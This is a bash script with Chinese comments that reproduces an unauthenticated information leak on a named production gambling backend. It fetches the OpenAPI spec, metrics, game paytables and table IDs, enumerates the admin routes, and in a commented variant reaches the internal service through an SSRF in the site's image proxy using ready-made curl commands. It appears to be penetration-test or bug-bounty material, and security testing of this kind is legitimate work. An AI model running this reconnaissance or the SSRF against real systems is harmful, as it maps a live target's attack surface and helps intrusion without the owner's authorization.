#!/usr/bin/env bash
# og-games-api（mt-prod 生产游戏后端）未授权信息暴露一键复现
# 用法: bash og_api_v2_unauth_recon.sh https://og-api-v2.mt-prod.ue2.monkeytilt.pro
# 前置: 公网可达；无需任何账号/Cookie/Token；本机若有系统代理需 --noproxy '*'（脚本已带）
set -u
H="${1:-https://og-api-v2.mt-prod.ue2.monkeytilt.pro}"
OUT="${OUT:-./og_api_v2_dump}"
mkdir -p "$OUT"
UA='curl/8.7.1'

get() { # get <path> <outfile>
  printf '%-62s ' "$1"
  curl -sk -m 20 --noproxy '*' -A "$UA" -o "$OUT/$2" \
       -w '%{http_code} %{size_download}\n' "$H$1"
}

echo "== 1. 文档面（匿名）"
get /openapi.json                 openapi.json      # 期望 200, info.title=og-games-api
get /docs                         docs.html         # 期望 200, "Swagger UI"
get /redoc                        redoc.html        # 常见 404，不影响结论
get /metrics                      metrics.txt       # 期望 200, http_requests_total

echo "== 2. 业务数据面（匿名可读）"
get /api/v1/games                 games.json        # 全部游戏 rtpBp/paytable
get /api/v1/tables                tables.json       # 在线桌台 + minBetCents/maxBetCents
get /api/v1/horseracing/stats     hr_stats.json
get /api/v1/horseracing/stats/horses hr_horses.json
get /api/v1/horseracing/stats/players hr_players.json
get /api/v1/horseracing/stats/recent hr_recent.json

echo "== 3. 鉴权基线 / 已禁用面（用来划界，不是漏洞）"
get /api/v1/wallet                wallet.json       # 期望 401 missing bearer token
get /api/v1/profile               profile.json      # 期望 401
get /api/v1/rounds                rounds.json       # 期望 401
get /api/v1/fairness/seeds        seeds.json        # 期望 401
get /api/v1/admin/whoami          admin_whoami.json # 期望 404 not found（admin 面被禁用/掩码）

echo "== 4. 取表 ID 后验桌台详情与 fairness（serverSeedHashed）"
TID=$(python3 - "$OUT/tables.json" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1])); print(d["items"][0]["id"])
except Exception: print("")
PY
)
if [ -n "$TID" ]; then
  get "/api/v1/tables/$TID"          table_one.json
  get "/api/v1/tables/$TID/fairness" table_fairness.json   # 期望 200 含 serverSeedHashed
  get "/api/v1/tables/$TID/state"    table_state.json      # 期望 401（需要 bearer）
fi

echo "== 5. 解析 OpenAPI：路由表 + admin 面 + 明示鉴权方案"
python3 - "$OUT/openapi.json" "$OUT/metrics.txt" <<'PY'
import json,sys,collections
try: s=json.load(open(sys.argv[1]))
except Exception as e: print("openapi 解析失败:",e); raise SystemExit
paths=s.get("paths",{})
print("openapi=%s title=%s version=%s paths=%d schemas=%d"%(
    s.get("openapi"), s.get("info",{}).get("title"), s.get("info",{}).get("version"),
    len(paths), len(s.get("components",{}).get("schemas",{}))))
print("securitySchemes =", json.dumps(s.get("components",{}).get("securitySchemes",{})))
adm=[p for p in paths if "admin" in p]
print("admin 路由 %d 条:"%len(adm))
for p in adm: print("   ", p, sorted(paths[p].keys()))
print("全部路由:")
for p in paths: print("   ", ",".join(sorted(paths[p].keys())).ljust(12), p)
try:
    lines=open(sys.argv[2],encoding="utf-8",errors="replace").read().splitlines()
    hits=[l for l in lines if l.startswith("http_requests_total")]
    paths_in_metrics=collections.Counter()
    for l in hits:
        import re
        m=re.search(r'path="([^"]+)"',l)
        if m: paths_in_metrics[m.group(1)]+=1
    print("metrics: %d 行, http_requests_total 序列 %d 条, 涉及路径 %d 个"%(
        len(lines), len(hits), len(paths_in_metrics)))
    print("内部业务指标示例:", [l.split()[0] for l in lines
        if l.startswith(("table_owned","ws_connections","casino_tx_open"))][:5])
except Exception as e:
    print("metrics 解析失败:",e)
PY

echo
echo "判定: 同时满足 ①/openapi.json=200 且 title=og-games-api ②/docs=200 Swagger UI"
echo "      ③/metrics=200 含 http_requests_total ④/api/v1/games=200 含 rtpBp"
echo "      ⇒ og-games-api 生产后端未授权信息暴露成立（info-leak，medium）。"
echo "边界: /api/v1/wallet、/profile、/rounds、/fairness/seeds 返回 401；/api/v1/admin/* 返回 404。"
echo "      说明泄露的是攻击面地图与游戏/桌台数据，不是凭据或资金明文。"


# ─────────────────────────────────────────────────────────────────────────────
# 变体 B：目标服务在私网、公网不可直连时，经站点图片代理 GET-SSRF 触达
#   （task#61 / finding_id=630 实测通路；2026-11-10，ARTEX macOS arm64，全程匿名）
#
# 前置（缺一不可）：
#   1) 站上存在「url 参数驱动、回显上游 2xx body」的匿名 GET-SSRF，本例形如
#      https://<site>/cdn/images/<任意随机hash>/?url=<URL编码的内网URL>
#   2) 该 SSRF 出口能解析并访问 og-api-v2.<cluster>.<env>.<brand>.pro
#   3) 本机有系统代理必须 curl --noproxy '*'；url 参数整段百分号编码
#   4) hash 只是缓存键（后端 key=md5(url)），每次换随机值避开缓存
# ─────────────────────────────────────────────────────────────────────────────
# B='https://<site>/cdn/images'
# API='http%3A%2F%2Fog-api-v2.mt-prod.ue2.<brand>.pro'
#
# curl -sS --noproxy '*' -o og_openapi.json  -w '%{http_code} %{size_download}\n' "$B/v4/?url=$API%2Fopenapi.json"
# curl -sS --noproxy '*' -o og_games.json    -w '%{http_code} %{size_download}\n' "$B/w1/?url=$API%2Fapi%2Fv1%2Fgames"
# curl -sS --noproxy '*' -o og_tables.json   -w '%{http_code} %{size_download}\n' "$B/w4/?url=$API%2Fapi%2Fv1%2Ftables"
# curl -sS --noproxy '*' -o og_metrics.txt   -w '%{http_code} %{size_download}\n' "$B/m1/?url=$API%2Fmetrics"
#
# 实测回显（task#61，finding_id=630）：
#   /openapi.json → 200 40371B  openapi 3.x, info.title=og-games-api, version=0.1.0,
#                   34 个 operation；含 /api/v1/admin/config/{scope}/{key}(put,delete)、
#                   /api/v1/launch/tokens(post)、/wallet、/rounds、/fairness/seeds
#   /api/v1/games  → 200 18295B  {"games":[{"gameId":"mines","rtpBp":9600,
#                                 "gridSizes":[25,36,49,64],"paytable":{"1":[1.0,...]}}]}
#   /api/v1/tables → 200 4460B   {"items":[{"id":"<uuid>","gameId":"roulette",
#                                 "region":"us-east-2","status":"open",
#                                 "minBetCents":100,"maxBetCents":100000}]}
#   /metrics       → 200 61203B  含 http_requests_total{path="/wallet",status="401"}、
#                                 {path="/admin/whoami",status="404"}
#
# 边界（别把"规范里有"当成"线上可打"）：
#   /api/v1/wallet、/api/v1/rounds、/api/v1/fairness/seeds、/api/v1/auth/* → 401
#   /api/v1/admin/* → 404（未挂载，拿不到后台会话）
#   故本发现对出金链路的价值是「完整接口契约 + 概率表 + 牌桌 ID 字典」，
#   不是凭据、不是资金数据。
